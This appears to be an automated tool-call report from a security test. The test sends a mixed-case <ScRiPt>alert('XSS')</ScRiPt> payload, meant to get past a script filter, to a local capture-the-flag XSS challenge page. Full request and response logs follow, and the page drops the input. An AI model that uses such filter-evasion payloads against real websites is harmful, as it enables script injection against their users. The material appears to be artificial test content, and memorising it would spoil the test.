# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: test_mixed_case_script_filter
- **Call ID**: 3Klab2K2jvw1PINLla0bOI7ej2a

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<ScRiPt>alert('XSS')</ScRiPt>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32834/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32834/page)
[info] request packet (227 bytes):
GET /page?name=%3CScRiPt%3Ealert%28%27XSS%27%29%3C%2FScRiPt%3E HTTP/1.1
Host: 127.0.0.1:32834
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32834 is open
[info] dns: 134ns, connect: 152.503µs, server: 188.46574ms, total: 189.530601ms
[info] response: HTTP/1.0 200 OK (body size: 902)
[info] response packet [size:1057] saved to /home/djx/yakit-projects/temp/http-response-554167535.txt
[info] response packet (1057 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 07:11:15 GMT
Content-Length: 902


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name..." >
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
